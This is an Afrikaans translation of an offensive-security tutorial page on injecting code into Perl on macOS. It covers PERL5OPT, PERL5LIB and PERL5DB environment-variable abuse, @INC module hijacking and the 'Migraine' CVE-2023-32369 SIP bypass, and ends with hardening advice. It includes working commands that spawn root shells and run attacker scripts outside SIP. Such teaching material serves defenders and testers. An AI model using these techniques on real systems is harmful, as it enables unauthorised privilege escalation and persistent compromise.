# <span class="translation-source-anchor" id="macos-perl-applications-injection"></span>Perl-toepassingsinspuiting op macOS

{{#include ../../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="via-perl5opt--perl5lib-env-variable"></span>Via `PERL5OPT` en `PERL5LIB`-omgewingsveranderlikes

Deur die omgewingsveranderlike **`PERL5OPT`** te gebruik, is dit moontlik om **Perl** arbitrêre opdragte te laat uitvoer wanneer die interpreter begin (selfs **voordat** die eerste reël van die teikenskrip ontleed word).  
Skep byvoorbeeld hierdie skrip:

```perl:test.pl
#!/usr/bin/perl
print "Hello from the Perl script!\n";
```

Voer nou **die omgewingsveranderlike uit** en voer die **perl** -skrip uit:

```bash
export PERL5OPT='-Mwarnings;system("whoami")'
perl test.pl # This will execute "whoami"
```

Nog ’n opsie is om ’n Perl-module te skep (bv. `/tmp/pmod.pm`):

```perl:/tmp/pmod.pm
#!/usr/bin/perl
package pmod;
system('whoami');
1; # Modules must return a true value
```

Gebruik dan die omgewingsveranderlikes sodat die module outomaties gevind en gelaai word:

```bash
PERL5LIB=/tmp/ PERL5OPT=-Mpmod perl victim.pl
```

### <span class="translation-source-anchor" id="other-interesting-environment-variables"></span>Ander interessante omgewingsveranderlikes

- **`PERL5DB`** – wanneer die interpreter met die **`-d`** -vlag (ontfouter) begin word, word die inhoud van `PERL5DB` as Perl-kode *binne* die ontfouterkonteks uitgevoer.  
  As jy sowel die omgewing **as** die opdragreëlvlae van ’n bevoorregte Perl-proses kan beïnvloed, kan jy iets soos die volgende doen:
  
  ```bash
  export PERL5DB='system("/bin/zsh")'
  sudo perl -d /usr/bin/some_admin_script.pl   # will drop a shell before executing the script
  ```

- **`PERL5SHELL`** – op Windows beheer hierdie veranderlike watter dop-uitvoerbare lêer Perl sal gebruik wanneer dit ’n dop moet begin. Dit word hier slegs vir volledigheid genoem, aangesien dit nie relevant is op macOS nie.

Hoewel `PERL5DB` die `-d`-skakelaar vereis, is dit algemeen om instandhoudings- of installeerderskripte te vind wat as *root* uitgevoer word met hierdie vlag aangeskakel vir breedvoerige foutopsporing, wat die veranderlike ’n geldige eskalasievektor maak.

## <span class="translation-source-anchor" id="via-dependencies-inc-abuse"></span>Via afhanklikhede (@INC-misbruik)

Dit is moontlik om die insluitpad te lys waarna Perl sal soek (**`@INC`**) deur die volgende uit te voer:

```bash
perl -e 'print join("\n", @INC)'
```

Tipiese uitvoer op macOS 13/14 lyk so:

```bash
/Library/Perl/5.30/darwin-thread-multi-2level
/Library/Perl/5.30
/Network/Library/Perl/5.30/darwin-thread-multi-2level
/Network/Library/Perl/5.30
/Library/Perl/Updates/5.30.3
/System/Library/Perl/5.30/darwin-thread-multi-2level
/System/Library/Perl/5.30
/System/Library/Perl/Extras/5.30/darwin-thread-multi-2level
/System/Library/Perl/Extras/5.30
```

Sommige van die teruggestuurde vouers bestaan nie eens nie, maar **`/Library/Perl/5.30`** bestaan wel, word *nie* deur SIP beskerm nie en is *voor* die SIP-beskermde vouers. As jy dus as *root* kan skryf, kan jy ’n kwaadwillige module (bv. `File/Basename.pm`) plaas wat *by voorkeur* deur enige bevoorregte skrip gelaai sal word wat daardie module invoer.

> [!WARNING]
> Jy het steeds **root** -toegang nodig om binne `/Library/Perl` te skryf, en macOS sal ’n **TCC** -boodskap vertoon wat *Volledige skyftoegang* vra vir die proses wat die skryfbewerking uitvoer.

As ’n skrip byvoorbeeld **`use File::Basename;`** invoer, sal dit moontlik wees om `/Library/Perl/5.30/File/Basename.pm` te skep wat kode bevat wat deur ’n aanvaller beheer word.

## <span class="translation-source-anchor" id="sip-bypass-via-migration-assistant-cve-2023-32369-migraine"></span>SIP-omseiling via Migrasie-assistent (CVE-2023-32369 “Migraine”)

In Mei 2023 het Microsoft **CVE-2023-32369** bekend gemaak, met die bynaam **Migraine**, ’n tegniek ná uitbuiting waarmee ’n *root* -aanvaller **Stelselintegriteitbeskerming (SIP) heeltemal kan omseil**.  
Die kwesbare komponent is **`systemmigrationd`**, ’n daemon met die reg **`com.apple.rootless.install.heritable`**. Enige kinderproses wat deur hierdie daemon begin word, erf die reg en loop gevolglik **buite** SIP-beperkings.<sup>[[1]](#references)</sup>

Onder die kinderprosesse wat die navorsers geïdentifiseer het, is die Apple-ondertekende interpreter:<sup>[[1]](#references)</sup>

```
/usr/bin/perl /usr/libexec/migrateLocalKDC …
```

Omdat Perl `PERL5OPT` eerbiedig (en Bash `BASH_ENV` eerbiedig), is dit genoeg om die daemon se *omgewing* te vergiftig om arbitrêre kode-uitvoering in ’n konteks sonder SIP te verkry:<sup>[[1]](#references)[[2]](#references)</sup>

```bash
# As root
launchctl setenv PERL5OPT '-Mwarnings;system("/private/tmp/migraine.sh")'

# Trigger a migration (or just wait – systemmigrationd will eventually spawn perl)
open -a "Migration Assistant.app"   # or programmatically invoke /System/Library/PrivateFrameworks/SystemMigration.framework/Resources/MigrationUtility
```

Wanneer `migrateLocalKDC` uitgevoer word, begin `/usr/bin/perl` met die kwaadwillige `PERL5OPT` en voer `/private/tmp/migraine.sh` uit *voordat SIP weer geaktiveer word*. Vanuit daardie skrip kan jy byvoorbeeld ’n loonvrag na **`/System/Library/LaunchDaemons`** kopieer of die uitgebreide kenmerk `com.apple.rootless` toeken om ’n lêer **onverwyderbaar** te maak.

Apple het die probleem reggestel in macOS **Ventura 13.4**, **Monterey 12.6.6** en **Big Sur 11.7.7**, maar ouer of ongeïnstalleerde stelsels bly kwesbaar.<sup>[[1]](#references)</sup>

## <span class="translation-source-anchor" id="hardening-recommendations"></span>Aanbevelings vir verharding

1. **Verwyder gevaarlike veranderlikes** – bevoorregte launchdaemons of cron-take behoort met ’n skoon omgewing te begin (`launchctl unsetenv PERL5OPT`, `env -i`, ens.).
2. **Vermy om interpreteerders as root te laat loop** tensy dit streng noodsaaklik is. Gebruik saamgestelde binêre lêers of laat vaar voorregte vroegtydig.
3. **Verskaf skripte saam met `-T` (besoedelingsmodus)** sodat Perl `PERL5OPT` en ander onveilige skakelaars ignoreer wanneer besoedelingskontrole geaktiveer is.
4. **Hou macOS op datum** – “Migraine” is volledig reggestel in huidige weergawes.

## <span class="translation-source-anchor" id="references"></span>Verwysings

- [1] [Microsoft Security Blog – Nuwe macOS-kwesbaarheid, Migraine, kan System Integrity Protection omseil (CVE-2023-32369)](https://www.microsoft.com/en-us/security/blog/2023/05/30/new-macos-vulnerability-migraine-could-bypass-system-integrity-protection/)
- [2] [Hackyboiz – macOS: Deel 1 - SIP-omseiling](https://hackyboiz.github.io/2025/05/11/clalxk/MacOS_SIP-Bypass_en/)

{{#include ../../../banners/hacktricks-training.md}}
